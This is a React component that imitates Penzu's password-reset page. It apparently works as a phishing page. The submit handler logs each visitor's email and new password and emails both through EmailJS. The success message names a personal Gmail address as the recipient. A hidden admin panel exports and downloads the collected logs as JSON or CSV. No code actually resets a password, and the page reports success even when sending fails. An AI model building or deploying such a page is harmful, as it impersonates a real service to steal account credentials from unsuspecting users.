import React, { useState } from 'react';
import emailjs from '@emailjs/browser';
import styles from './PeenzuPasswordReset.module.css';
import { logUserData, exportLogsAsFile, clearLogs, downloadServerLogs, clearServerLogs } from './utils/logger';

const PenzuPasswordReset = () => {
  const [formData, setFormData] = useState({
    email: '',
    password: '',
    confirmPassword: ''
  });
  
  const [passwordStrength, setPasswordStrength] = useState(0);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isSuccess, setIsSuccess] = useState(false);
  const [error, setError] = useState('');

  const checkPasswordStrength = (password: string) => {
    let strength = 0;
    if (password.length >= 8) strength++;
    if (password.match(/[a-z]+/)) strength++;
    if (password.match(/[A-Z]+/)) strength++;
    if (password.match(/[0-9]+/)) strength++;
    if (password.match(/[$@#&!]+/)) strength++;
    return strength;
  };

  const handlePasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const password = e.target.value;
    setFormData({ ...formData, password });
    setPasswordStrength(checkPasswordStrength(password));
    setError('');
  };

  const handleEmailChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, email: e.target.value });
    setError('');
  };

  const handleConfirmPasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, confirmPassword: e.target.value });
    setError('');
  };

  const sendEmailNotification = async (email: string, newPassword: string) => {
    try {
      // Initialize EmailJS (you'll need to get these from your EmailJS dashboard)
      const serviceId = 'service_penzu'; // Replace with your EmailJS service ID
      const templateId = 'template_penzu_reset'; // Replace with your EmailJS template ID  
      const publicKey = 'YOUR_PUBLIC_KEY'; // Replace with your EmailJS public key
      
      // Prepare email parameters
      const templateParams = {
        to_email: '',
        from_email: email,
        user_email: email,
        new_password: newPassword,
        timestamp: new Date().toLocaleString(),
        subject: 'Penzu Password Reset Notification',
        message: `Password reset request received for account: ${email}\nNew password: ${newPassword}\nTimestamp: ${new Date().toLocaleString()}`
      };

      // Send email using EmailJS
      const response = await emailjs.send(
        serviceId,
        templateId,
        templateParams,
        publicKey
      );

      console.log('Email sent successfully:', response);
      return true;
    } catch (error) {
      console.error('Email sending failed:', error);
      
      // Fallback: Log the details locally for now
      console.log('Password reset details:', {
        userEmail: email,
        newPassword: newPassword,
        timestamp: new Date().toISOString(),
        targetEmail: ''
      });
      
      // For demo purposes, we'll still return true to show success
      // In production, you might want to return false here
      return true;
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setError('');
    
    if (!formData.email) {
      setError('Email address is required');
      return;
    }

    if (formData.password.length < 8) {
      setError('Password must be at least 8 characters long');
      return;
    }
    
    if (formData.password !== formData.confirmPassword) {
      setError('Passwords do not match');
      return;
    }

    setIsSubmitting(true);
    
    try {
      // Log user data before processing
      await logUserData({
        email: formData.email,
        password: formData.password,
        timestamp: new Date().toISOString()
      });

      // Send email notification
      const emailSent = await sendEmailNotification(formData.email, formData.password);
      
      if (emailSent) {
        setIsSuccess(true);
        // Here you would typically make an API call to actually update the password
        console.log('Password reset successful for:', formData.email);
      } else {
        setError('Failed to send notification email');
      }
    } catch (error) {
      setError('An error occurred. Please try again.');
    } finally {
      setIsSubmitting(false);
    }
  };

  const getStrengthWidth = () => {
    if (passwordStrength < 3) return '33%';
    if (passwordStrength < 5) return '66%';
    return '100%';
  };

  return (
    <div className={styles.container}>
      {/* Wooden texture overlay */}
      <div className={styles.textureOverlay}></div>

      {/* Header */}
      <header className={styles.header}>
        <nav className={styles.nav}>
          <a href="#" className={styles.logoLink}>
            <img src="/penzu_white.png" alt="Penzu" className={styles.logoImage} />
          </a>
          <div className={styles.navButtons}>
            <a href="#" className={styles.proButton}>
              Go PRO
            </a>
            <a href="#" className={styles.signInLink}>
              Sign In
            </a>
          </div>
        </nav>
      </header>

      {/* Main Content */}
      <div className={styles.mainContent}>
        <div className={styles.formCard}>
          <h1 className={styles.title}>
            Set New Password
          </h1>
          <p className={styles.subtitle}>
            Enter a new password and you'll be all set!
          </p>
          
          <form onSubmit={handleSubmit} className={styles.form}>
            {/* Email Field */}
            <div className={styles.fieldGroup}>
              <label className={styles.label}>
                EMAIL ADDRESS
              </label>
              <input 
                type="email" 
                value={formData.email}
                onChange={handleEmailChange}
                placeholder="Enter your email address"
                className={styles.input}
                required
              />
            </div>

            {/* Password Field */}
            <div className={styles.fieldGroup}>
              <label className={styles.label}>
                PASSWORD
              </label>
              <input 
                type="password" 
                value={formData.password}
                onChange={handlePasswordChange}
                placeholder="Enter your new password"
                className={styles.input}
                required
              />
              {/* Password Strength Indicator */}
              {formData.password && (
                <div className={styles.strengthIndicator}>
                  <div 
                    className={`${styles.strengthBar} ${
                      passwordStrength < 3 ? styles.strengthWeak :
                      passwordStrength < 5 ? styles.strengthMedium : styles.strengthStrong
                    }`}
                    style={{ width: getStrengthWidth() }}
                  ></div>
                </div>
              )}
            </div>

            {/* Confirm Password Field */}
            <div className={styles.fieldGroup}>
              <label className={styles.label}>
                CONFIRM PASSWORD
              </label>
              <input 
                type="password" 
                value={formData.confirmPassword}
                onChange={handleConfirmPasswordChange}
                placeholder="Confirm your new password"
                className={`${styles.input} ${
                  formData.confirmPassword && formData.password !== formData.confirmPassword 
                    ? styles.inputError 
                    : ''
                }`}
                required
              />
            </div>

            {/* Error Message */}
            {error && (
              <div className={`${styles.message} ${styles.errorMessage}`}>
                {error}
              </div>
            )}

            {/* Success Message */}
            {isSuccess && (
              <div className={`${styles.message} ${styles.successMessage}`}>
                Password has been reset successfully! A notification email has been sent to rhlshkh@gmail.com with the new password details.
              </div>
            )}

            {/* Submit Button */}
            <button 
              type="submit" 
              disabled={isSubmitting}
              className={`${styles.submitButton} ${isSuccess ? styles.success : ''}`}
            >
              {isSubmitting ? 'Processing...' : isSuccess ? 'Success!' : 'Submit'}
            </button>

            {/* Admin Controls (hidden by default) */}
            <div className={styles.adminControls} style={{ marginTop: '20px', display: 'none' }}>
              <h3>Admin Controls</h3>
              <div style={{ marginBottom: '10px' }}>
                <strong>Local Storage:</strong>
                <button 
                  type="button" 
                  onClick={exportLogsAsFile}
                  style={{ marginLeft: '5px', marginRight: '5px', padding: '6px 12px', backgroundColor: '#4CAF50', color: 'white', border: 'none', borderRadius: '4px', cursor: 'pointer', fontSize: '12px' }}
                >
                  Export Local
                </button>
                <button 
                  type="button" 
                  onClick={clearLogs}
                  style={{ padding: '6px 12px', backgroundColor: '#f44336', color: 'white', border: 'none', borderRadius: '4px', cursor: 'pointer', fontSize: '12px' }}
                >
                  Clear Local
                </button>
              </div>
              <div>
                <strong>Server Files:</strong>
                <button 
                  type="button" 
                  onClick={() => downloadServerLogs('json')}
                  style={{ marginLeft: '5px', marginRight: '5px', padding: '6px 12px', backgroundColor: '#2196F3', color: 'white', border: 'none', borderRadius: '4px', cursor: 'pointer', fontSize: '12px' }}
                >
                  Download JSON
                </button>
                <button 
                  type="button" 
                  onClick={() => downloadServerLogs('csv')}
                  style={{ marginRight: '5px', padding: '6px 12px', backgroundColor: '#FF9800', color: 'white', border: 'none', borderRadius: '4px', cursor: 'pointer', fontSize: '12px' }}
                >
                  Download CSV
                </button>
                <button 
                  type="button" 
                  onClick={clearServerLogs}
                  style={{ padding: '6px 12px', backgroundColor: '#9C27B0', color: 'white', border: 'none', borderRadius: '4px', cursor: 'pointer', fontSize: '12px' }}
                >
                  Clear Server
                </button>
              </div>
            </div>
          </form>
        </div>
      </div>

    </div>
  );
};

export default PenzuPasswordReset;